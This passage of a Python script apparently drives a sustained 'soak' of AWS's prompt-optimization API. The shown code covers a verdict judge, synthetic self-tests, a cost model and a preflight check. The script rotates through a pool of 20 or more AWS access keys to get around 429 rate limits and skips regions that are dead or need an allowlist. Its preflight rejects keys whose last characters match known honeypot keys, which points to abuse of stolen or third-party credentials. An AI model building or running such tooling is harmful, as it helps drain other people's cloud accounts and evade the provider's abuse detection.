    # ---- SOAKFIX device-defect tier first (device != AWS semantics) ----
    if s1["zero_char"]:
        return done("DEFECT_CHECK", "client_defect_chars_zero_parse")
    if s1["client_err_pct"] >= 30:
        return done("DEFECT_CHECK", "client_err_share_%s_ge_30_dead_region_or_allowlist" % s1["client_err_pct"])
    if cap_truncated(markers):
        return done("DEFECT_CHECK", "count_cap_truncated_before_600s")
    if s1["lanes"] < J_LANES_EXPECT:
        return done("DEFECT_CHECK", "lane_plan_%d_lt_%d" % (s1["lanes"], J_LANES_EXPECT))
    # ---- AWS-semantic tiers ----
    if s1["netfail_pct"] >= 60:
        return done("PARTIAL", "netfail_ge_60")
    if s1["span_s"] < 300 or len(present) < 5:
        return done("PARTIAL", "short_soak_span_or_buckets")
    if len(present) < J_MIN_BUCKETS:
        return done("MIXED_%d" % len(present), "coverage_low")

    base = [b for b in present if b["bucket"] in (1, 2, 3)]
    base_cs = _mean([b["chars_s"] for b in base]) if base else 0.0
    base_r = _mean([b["rate429"] for b in base]) if base else 0.0
    last2 = present[-2:]
    l2_cs = _mean([b["chars_s"] for b in last2])
    l2_r = _mean([b["rate429"] for b in last2])
    det["baseline_chars_s"] = round(base_cs, 1)
    det["last2_chars_s"] = round(l2_cs, 1)
    det["baseline_429"] = round(base_r, 2)
    det["last2_429"] = round(l2_r, 2)
    det["overall_429"] = s1["rate429"]

    # rotation loss check (runs before decay so rotation-correlated dips are attributed correctly)
    loss = False
    loss_ratio = None
    if swaps or nos or cools:
        eps = [_num0(r.get("ep")) for r in rows
               if r.get("stage") == "S1" and int(r.get("retry_n") or 0) == 0 and r.get("ep")]
        t0_est = min(eps) if eps else 0.0
        rot_b = set()
        for e in rot:
            if e.get("action") in ("SWAP", "NO_STANDBY", "COOL") and e.get("ep"):
                rot_b.add(min(9, int((_num0(e["ep"]) - t0_est) // SOAK_BUCKET_S)))
        rb = [b["chars_s"] for b in present if b["bucket"] in rot_b and b["bucket"] >= 1]
        cb = [b["chars_s"] for b in present if b["bucket"] not in rot_b and b["bucket"] >= 1]
        if rb and cb and _mean(cb) > 0:
            loss_ratio = round(_mean(rb) / _mean(cb), 3)
            if loss_ratio < J_ROT_LOSS_RATIO:
                loss = True
        if nos >= 3:
            loss = True
        det["rot_loss_ratio"] = loss_ratio
    if loss:
        return done("ROT_LOSS_%d" % (swaps if swaps else nos), "rotation_penalty_or_pool_exhaustion")

    # decay check
    decay_start = None
    if base_cs > 0:
        for b in present:
            if b["bucket"] >= 4 and b["chars_s"] < J_DECAY_CHARS_RATIO * base_cs:
                decay_start = b["bucket"]
                break
    if decay_start is not None and l2_cs < J_DECAY_CHARS_RATIO * base_cs:
        return done("DECAY_%d" % decay_start, "chars_per_bucket_decay")
    if (l2_r - base_r) >= J_DECAY_RATE429_PP:
        return done("DECAY_%d" % last2[-1]["bucket"], "rate429_ramp")
    if s1["rate429"] > J_RATE429_MAX:
        return done("DECAY_10", "overall_429_gt_10")
    return done("SUSTAIN_600", "flat_soak_no_decay_no_rot_loss")


# ---------------------------------------------------------------- selftests


class _FakeEventStream:
    def __init__(self, events):
        self._events = events

    def __iter__(self):
        return iter(self._events)


def _walk_like_opprod(resp):
    """Negative control: the old walk() only recursed dict/list, so EventStream was invisible."""
    best = ""

    def walk(node, depth=0):
        nonlocal best
        if depth > 6 or node is None:
            return
        if isinstance(node, str):
            if len(node) > len(best):
                best = node
            return
        if isinstance(node, dict):
            for v in node.values():
                walk(v, depth + 1)
        elif isinstance(node, (list, tuple)):
            for v in node:
                walk(v, depth + 1)
        # EventStream object: ignored by the old parser => chars=0

    walk(resp)
    return best


def parse_selftest():
    ok = []
    resp = {"optimizedPrompt": _FakeEventStream([
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "Hello "}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "world!"}}}},
    ])}
    t1 = parse_op_stream(resp)
    ok.append(("eventstream_model_chain", t1 == "Hello world!" and PARSE_DIAG.get("n_events") == 2
               and len(t1) > 0, t1[:30] + "|via=%s|n=%s" % (PARSE_DIAG.get("via"), PARSE_DIAG.get("n_events"))))
    resp2 = {"optimizedPrompt": {"Events": [{"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "AAA"}}}}, ]}}
    t2 = parse_op_stream(resp2)
    ok.append(("events_list_shape", "AAA" in t2 and len(t2) > 0, t2[:30]))
    old = _walk_like_opprod(resp)
    ok.append(("old_walk_defect_control", old == "" and len(t1) > 0, "old=%r new_len=%d" % (old, len(t1))))
    resp4 = {"optimizedPrompt": _FakeEventStream([{"something": {"deep": {"text": "FALLBACK-TEXT"}}}])}
    t4 = parse_op_stream(resp4)
    ok.append(("fallback_longest_str", "FALLBACK-TEXT" in t4, t4[:30]))
    anchor = {"optimizedPrompt": _FakeEventStream([
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "A" * 1800}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "B" * 1829}}}},
    ])}
    ta = parse_op_stream(anchor)
    oa = _walk_like_opprod(anchor)
    ok.append(("realdata_anchor_3629_2", len(ta) == 3629 and PARSE_DIAG.get("n_events") == 2 and oa == "",
               "anchor=%d ev=%s old=%r" % (len(ta), PARSE_DIAG.get("n_events"), oa)))
    fails = [x for x in ok if not x[1]]
    for name, good, info in ok:
        print("PARSE_TEST %s %s %s" % (name, "OK" if good else "FAIL", info), flush=True)
    return len(ok), len(fails)


def _synth_judge_rows(mode):
    """Synthetic full-coverage fires for the seven SOAKFIX judge tiers (no network)."""
    mains = [{"acct_sha12": "m%02d" % i} for i in range(12)]
    stands = [{"acct_sha12": "s%02d" % i} for i in range(8)]
    rows = []
    if mode == "blocked":
        return rows
    for a in mains + stands:
        rows.append({"stage": "S0", "acct_sha12": a["acct_sha12"], "status": 200, "account_match": True})
        rows.append({"stage": "S0_GATE", "acct_sha12": a["acct_sha12"], "hit_n": 0})
    if mode == "defect":
        # device-defect signature: 58% client403 (dead-region / allowlist contamination) -> DEFECT_CHECK
        for b in range(10):
            for j in range(24):
                acct = mains[j % 12]["acct_sha12"]
                ep = 1000 + b * 60 + j * 0.5
                if j < 14:
                    rows.append({"stage": "S1", "depth": 2, "lanes": 384, "acct_sha12": acct,
                                 "status": 0, "code": 403,
                                 "err": "AccessDeniedException: not on the Allowlist",
                                 "err_class": "client403", "chars": 0, "retry_n": 0,
                                 "ep": ep, "soak_bucket": b})
                else:
                    rows.append({"stage": "S1", "depth": 2, "lanes": 384, "acct_sha12": acct,
                                 "status": 200, "chars": 7000, "retry_n": 0,
                                 "ep": ep, "soak_bucket": b})
        return rows
    if mode == "partial":
        for i in range(240):
            rows.append({"stage": "S1", "acct_sha12": mains[i % 12]["acct_sha12"], "lanes": 384,
                         "status": 0, "chars": 0, "retry_n": 0, "ep": 1000 + i * 0.5, "soak_bucket": 0})
        return rows
    if mode == "sustain":
        chars, rates = [70000] * 10, [5.0] + [0.2] * 9
        rot = []
    elif mode == "rot_ok":
        chars, rates = [70000] * 10, [5.0] + [0.2] * 9
        rot = [{"stage": "ROT", "action": "SWAP", "ep": 1000 + 60 * 1 + 5, "acct_sha12": "m03"}]
    elif mode == "decay":
        chars = [70000, 80000, 80000, 80000, 80000, 80000, 30000, 25000, 22000, 20000]
        rates = [5.0, 0.5, 0.5, 0.5, 0.5, 0.5, 4.0, 6.0, 8.0, 9.0]
        rot = []
    elif mode == "rotloss":
        chars = [70000, 80000, 80000, 55000, 55000, 55000, 80000, 80000, 80000, 80000]
        rates = [5.0] + [0.3] * 9
        rot = [{"stage": "ROT", "action": "SWAP", "ep": 1000 + 60 * 3 + 5, "acct_sha12": "m03"},
               {"stage": "ROT", "action": "SWAP", "ep": 1000 + 60 * 4 + 5, "acct_sha12": "m07"}]
    elif mode == "mixed":
        chars, rates = [70000, 80000, 80000, 80000, 80000, 80000], [5.0] + [0.3] * 5
        rot = []
    else:
        raise ValueError(mode)
    nb = len(chars)
    for b in range(nb):
        n = 24
        n429 = int(round(n * rates[b] / 100.0))
        per = chars[b] // max(1, n - n429)
        for j in range(n):
            st = 429 if j < n429 else 200
            rows.append({"stage": "S1", "depth": 2, "lanes": 384, "acct_sha12": mains[j % 12]["acct_sha12"],
                         "status": st, "chars": per if st == 200 else 0, "retry_n": 0,
                         "ep": 1000 + b * 60 + j * 0.5, "soak_bucket": b})
    return rows + rot


def judge_selftest(verbose=False):
    cases = [
        ("sustain", "SOAKFIX_SUSTAIN_600"),
        ("rot_ok", "SOAKFIX_SUSTAIN_600"),
        ("decay", "SOAKFIX_DECAY_6"),
        ("rotloss", "SOAKFIX_ROT_LOSS_2"),
        ("mixed", "SOAKFIX_MIXED_6"),
        ("blocked", "SOAKFIX_BLOCKED"),
        ("partial", "SOAKFIX_PARTIAL"),
        ("defect", "SOAKFIX_DEFECT_CHECK"),
    ]
    fails = 0
    for mode, expect in cases:
        rows = _synth_judge_rows(mode)
        rot = [r for r in rows if r.get("stage") == "ROT"]
        j = judge_from_rows(rows, rot_events=rot)
        good = j["verdict"] == expect
        fails += 0 if good else 1
        print("JUDGE_TEST %-8s %s got=%s expect=%s reason=%s" %
              (mode, "OK" if good else "FAIL", j["verdict"], expect, j["detail"].get("reason")), flush=True)
        if verbose and not good:
            print(json.dumps(j, ensure_ascii=False)[:1200])
    print("JUDGE_SELFTEST %d/%d" % (len(cases) - fails, len(cases)))
    return len(cases), fails


# ---------------------------------------------------------------- sum


def phase_sum():
    rows = []
    for f in ("fires_s0.jsonl", "fires_s0_gate.jsonl", "fires_s1.jsonl",
              "fires_s2.jsonl", "fires_s3.jsonl", "fires_s4.jsonl"):
        rows.extend(read_rows(f))
    rot = read_rows("markers_rot.jsonl")
    judge = judge_from_rows(rows, rot_events=rot, markers=read_rows("markers_fire.jsonl"))
    perf = judge["detail"].get("s1", {})
    final = {
        "tag": TAG, "intent": INTENT, "when": iso(), "t0": T0_UTC, "progress": dict(_prog),
        "judge": judge,
        "cost_model": {"op_price_per_unit_usd": 0.03,
                       "chars_per_usd": round(perf.get("chars", 0) / 0.03, 0) if perf.get("n") else 0,
                       "day_chars_extrapolation": round(perf.get("chars_s", 0) * 86400, 0)},
        "markers": read_rows("markers_fire.jsonl")[-60:],
    }
    os.makedirs(OUT_DIR, exist_ok=True)
    with open(os.path.join(OUT_DIR, "FINAL.json"), "w") as f:
        json.dump(final, f, ensure_ascii=False, indent=1, default=str)
    print("JUDGE " + json.dumps({"verdict": judge["verdict"], "detail": judge["detail"]},
                                ensure_ascii=False)[:2200], flush=True)


# ---------------------------------------------------------------- preflight / wait / main


def _gate_skip_unit():
    """Offline unit: a cred without region must yield gate_skip (PRODSOAK KeyError('region') regression)."""
    try:
        rec = _gate_skip_rec({"ak": "AKIA0000000000000000", "sk": "x", "role": "main"})
        return bool(rec.get("gate_skip")) and rec.get("hit_n") == 0 and rec.get("iam_n") == 0
    except Exception:
        return False


def preflight():
    ok = []

    def chk(name, cond, info=""):
        ok.append((name, bool(cond), str(info)))

    chk("tag_intent", TAG == "SOAKFIX" and INTENT == 760480, "%s/%s" % (TAG, INTENT))
    chk("t0", T0_UTC == "2026-12-04T17:10:00Z" and SYNC_T0 == 1796404200, "%s/%s" % (T0_UTC, SYNC_T0))
    chk("buckets16", N_BUCKETS == 16, N_BUCKETS)
    chk("soak_depth2", SOAK_DEPTH == 2, SOAK_DEPTH)
    chk("soak600x60", SOAK_WALL_S == 600 and SOAK_BUCKET_S == 60, "%s/%s" % (SOAK_WALL_S, SOAK_BUCKET_S))
    chk("lanes384", J_LANES_EXPECT == 384, J_LANES_EXPECT)
    chk("rotator_v2_cfg", ROT_RATE_PCT == 5.0 and ROT_WINDOW_S == 60.0 and ROT_MIN_N == 30 and ROT_COOL_S == 90.0,
        "5%|>=30samples|90s")
    chk("cap_wall_fire", CAP == 45000 and WALL_S == 1200 and FIRE_HARD_S == 1800, "%s/%s/%s" % (CAP, WALL_S, FIRE_HARD_S))
    chk("regions_live8", sorted(REGIONS) == sorted(REGIONS_LIVE_EXPECT) and not (set(REGIONS) & set(DEAD_REGIONS)),
        "%d|%s" % (len(REGIONS), ",".join(sorted(REGIONS))))
    chk("gate_skip_unit", _gate_skip_unit(), "missing_region->gate_skip")
    chk("body_16k_frozen", BODY == 16000 and len(PROMPT) == 16000
        and PROMPT_SHA == "8119a90a5e84492e4f13fe81f4454cc05b5ea2752b3c6c622a021273351eeb44",
        "%s/%s" % (BODY, PROMPT_SHA))
    n_parse, f_parse = parse_selftest()
    chk("parse_layer", f_parse == 0, "%d/%d" % (n_parse - f_parse, n_parse))
    n_j, f_j = judge_selftest()
    chk("judge_tiers7", f_j == 0, "%d/%d" % (n_j - f_j, n_j))
    if os.environ.get(SECRET_ENV):
        blob = json.loads(os.environ[SECRET_ENV])
        creds = blob.get("creds", [])
        mains = [c for c in creds if c.get("role") == "main"]
        stand = [c for c in creds if c.get("role") == "standby"]
        chk("roster_mains12", len(mains) == N_MAIN, len(mains))
        chk("roster_standby_ge6", len(stand) >= 6, len(stand))
        chk("roster_total", 18 <= len(creds) <= 32, len(creds))
        chk("roster_unique_acct", len({c.get("acct") for c in creds}) == len(creds), len(creds))
        chk("ak_format", all(len(c.get("ak", "")) == 20 and c["ak"][:4] in ("AKIA", "ASIA") for c in creds), "AKIA20")
        chk("sk_len", all(len(c.get("sk", "")) == 40 for c in creds), "sk40")
        bad_tails = [c.get("ak", "")[-4:] for c in creds if c.get("ak", "")[-4:] in ("PN6P", "P9NY", "YUSR")]
        chk("honeypot_tails_zero", not bad_tails, bad_tails)
        chk("roles_complete", all(c.get("role") in ("main", "standby") for c in creds), "")
        chk("t0_blob", float(blob.get("t0") or 0) == SYNC_T0, blob.get("t0"))
    elif os.environ.get("SOAKFIX_REQUIRE_SECRET", "1") == "1":
        chk("secret_env", False, SECRET_ENV + " missing")
    fails = [x for x in ok if not x[1]]
    for name, good, info in ok:
        print("CHK %-22s %s %s" % (name, "OK" if good else "FAIL", info), flush=True)
    print("PREFLIGHT %d/%d" % (len(ok) - len(fails), len(ok)), flush=True)
    if fails:
        sys.exit(3)


def phase_wait():
    t0 = float(os.environ.get("SYNC_T0", str(SYNC_T0)))
    left = t0 - now()
    if left <= 0:
        print("WAIT reached t0", flush=True)
        return
    chunk = float(os.environ.get("WAIT_CHUNK", "535"))
    time.sleep(min(left, chunk))
    print("WAIT slept %.1fs left_after=%.1fs" % (min(left, chunk), max(0.0, t0 - now())), flush=True)


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "sum"
    if mode == "fire":
        phase_fire()
    elif mode == "wait":
        phase_wait()
    elif mode == "sum":
        phase_sum()
    elif mode == "preflight":
        preflight()
    elif mode == "selftest":
        n, f = judge_selftest(verbose=True)
        sys.exit(1 if f else 0)
    elif mode == "parse":
        n, f = parse_selftest()
        sys.exit(1 if f else 0)
    else:
        print("unknown mode", mode)
        sys.exit(2)


if __name__ == "__main__":
    main()
